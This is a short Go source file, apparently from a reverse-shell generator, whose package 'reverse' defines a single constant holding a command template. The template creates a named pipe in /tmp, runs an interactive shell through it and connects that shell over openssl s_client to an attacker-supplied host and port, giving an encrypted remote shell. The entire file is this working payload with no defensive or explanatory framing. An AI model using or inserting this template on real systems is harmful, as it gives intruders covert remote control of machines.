package reverse
const OpenSSLMknod = `cd /tmp; mknod %s p; sh -i < %s 2>&1 | openssl s_client -quiet -connect %s:%d > %s; rm %s;`
